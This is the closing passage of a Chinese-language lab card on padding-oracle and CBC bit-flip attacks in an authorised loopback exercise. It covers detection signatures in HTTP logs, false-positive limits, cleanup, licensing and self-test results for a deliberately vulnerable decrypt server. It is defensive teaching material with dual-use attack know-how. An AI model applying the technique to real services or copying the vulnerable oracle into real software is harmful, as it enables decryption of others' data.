  - 漏洞模式单次恢复在 HTTP 服务侧呈现：大量同源（实验中为 `127.0.0.1`）`POST /decrypt` 请求，请求 hex body 长度固定（本卡单块测试固定 64 个 hex 字符 = 32 字节），前 32 个 hex 字符（前置块）频繁变化且呈字典序尝试，后 32 个 hex 字符（目标块 `Y`）**在连续上千次请求中完全不变**。
  - 状态码分布：漏洞服务出现密集 `400` 夹杂少量 `200`（每个恢复字节命中一次 200，加上末字节假阳性偶发 200）；EtM 服务则全为 `400` 且 `Content-Length` 与响应体逐字节相同（`{"error":"invalid_ciphertext"}`，长度固定），没有状态码交替信号。
- **生产观测字段与误报边界**：参考主文档 [PaddingOracle与CBC翻转.md](../PaddingOracle与CBC翻转.md) §8.1–8.2（`client_ip`、`uri`、`http_status`、响应字节数、密文后缀块重复率、TLS fatal alert 20 / `bad_record_mac` 日志字段）。误报边界：密钥轮换/多后端 MAC 键不一致会导致同一密文间歇失败；客户端编码 bug 会破坏整体 Base64；WAF 统一拦截会让后端日志缺失失败记录。
- **ATT&CK 核对**：本卡为授权回环教学实验，不直接对应 ATT&CK 攻击行为；映射到真实对外 Web 解密接口利用时先核对 `T1190`（*Exploit Public-Facing Application*，写卡时按场景核对）。

## 清理与回滚

1. **进程与端口**：脚本正常结束或异常退出均会执行 `finally` 中的 `server.shutdown()` 与 `server.server_close()`。若用外部终端强制中断（Ctrl+C），Windows 用 `Get-NetTCPConnection -LocalPort <LOCAL_PORT> -State Listen` 核对是否残留本实验 `python.exe` 进程并结束它；Linux/macOS 用 `ss -ltnp` 或 `lsof -iTCP:<LOCAL_PORT>` 检查。
2. **文件清理**：本卡不写临时文件、不生成证书或私钥落盘。删除自行拼接保存的 `padding_oracle_lab.py` 与 `__pycache__/` 即可回滚，无需撤销任何系统配置、注册表或证书信任库变更。
3. **环境清理**：若为此专门安装了 `cryptography` 的隔离虚拟环境，删除该临时 venv 目录即可；不影响系统 Python 或项目依赖锁文件。
4. **禁止的回滚/变通做法**：不要为了“跑通对拍”去掉 `host != "127.0.0.1"` 检查去测外部主机，也不要把易受攻击代码复制进生产项目做“临时调试接口”。

## 来源与许可

- **算法与协议依据**：RFC 5246 §6.2.3.2（[上游原文/rfc/rfc5246.txt](../上游原文/rfc/rfc5246.txt) 第 1223–1280 行，IETF Trust 许可）；PKCS#7 规则对照 CTF Wiki [padding.md](../上游原文/ctf-wiki/docs/zh/docs/crypto/blockcipher/mode/padding.md)（commit `197f49fafc7fc5b22b332f1bd1ce8e2dd27d4027`，CC BY-NC-SA 4.0，**独立归档，不并入自写 MIT 内容**）与 [padding-oracle-attack.md](../上游原文/ctf-wiki/docs/zh/docs/crypto/blockcipher/mode/padding-oracle-attack.md) 第 20–51 行。
- **客户端 oracle 契约参考**：`python-paddingoracle`（`https://github.com/mwielgoszewski/python-paddingoracle`，固定 commit `0b6c100515c60e0236fa4c0fcc79ba47748cf857`，BSD 3-Clause，[上游 LICENSE](../上游原文/python-paddingoracle/LICENSE)，[上游 paddingoracle.py](../上游原文/python-paddingoracle/paddingoracle.py) 第 15–65 行），取得时间 `2026-12-24`，**独立归档，不并入自写 MIT 内容**。本卡 Python 代码为本项目独立编写，未复制或调用该库源码。
- **第三方运行库**：本卡运行时使用 Python 包 `cryptography`（PyPI 包，Apache-2.0 OR BSD-3-Clause 双许可；本机实测导入版本 `46.0.7`，仓库地址 `https://github.com/pyca/cryptography`），其 AES-CBC/AESGCM/HKDF 后端绑定 OpenSSL（OpenSSL 3.x Apache-2.0），本卡不把 `cryptography` 库字节复制进仓库，仅声明依赖版本与许可。
- **本地核对情况（真实执行记录）**：本卡三个正式 `python` 代码块按 1→2→3 顺序拼成临时脚本后，在本机 Python `3.12` + `cryptography` `46.0.7` 环境实际执行了：
  1. `python -m py_compile`：退出码 `0`。
  2. 离线模式 `python padding_oracle_lab.py`：退出码 `0`，其中一次实测输出为 `{"aead_recovery_blocked": true, "aead_uniform_rejects_of_64": 64, "bit_flip_target_block_changed": true, "etm_recovery_blocked": true, "etm_uniform_rejects_of_64": 64, "vulnerable_oracle_queries": 5902, "vulnerable_recovered": true}`（查询数每次运行随机浮动）。
  3. 回环模式 `python padding_oracle_lab.py --http-selftest --port 0`（`--port 0` 由内核分配空闲回环端口）：退出码 `0`，同次实测 `http_vulnerable_recovered: true`、`http_vulnerable_queries: 2050`、`http_etm_blocked: true`、`http_etm_client_calls: 34`。
  4. 非回环拒绝检查：传入 `--host 0.0.0.0` 时退出码为 `1`，输出 `refusing non-loopback host: only 127.0.0.1 is allowed`。

  上述测试在开发过程中曾暴露出 `vuln_cbc` 分支误把 `PaddingInvalid` 包装成统一异常导致恢复失败的实现缺陷，修正分流后才得到以上通过结果，此处如实记录。未在公网或第三方主机运行，未对 OpenSSL TLS 二进制记录层做在线 oracle 探测。证据状态按约定记为 **`静态摘录`**（代码依据上游规范与归档源码静态设计，附本地自证核对，不标生产/外部靶场实测）。
- **自写许可与适用条件**：本卡中文说明与全部 Python 代码由本项目编写，采用 **MIT** 许可。仅用于自有隔离回环学习、CTF 出题调试与防御验证。
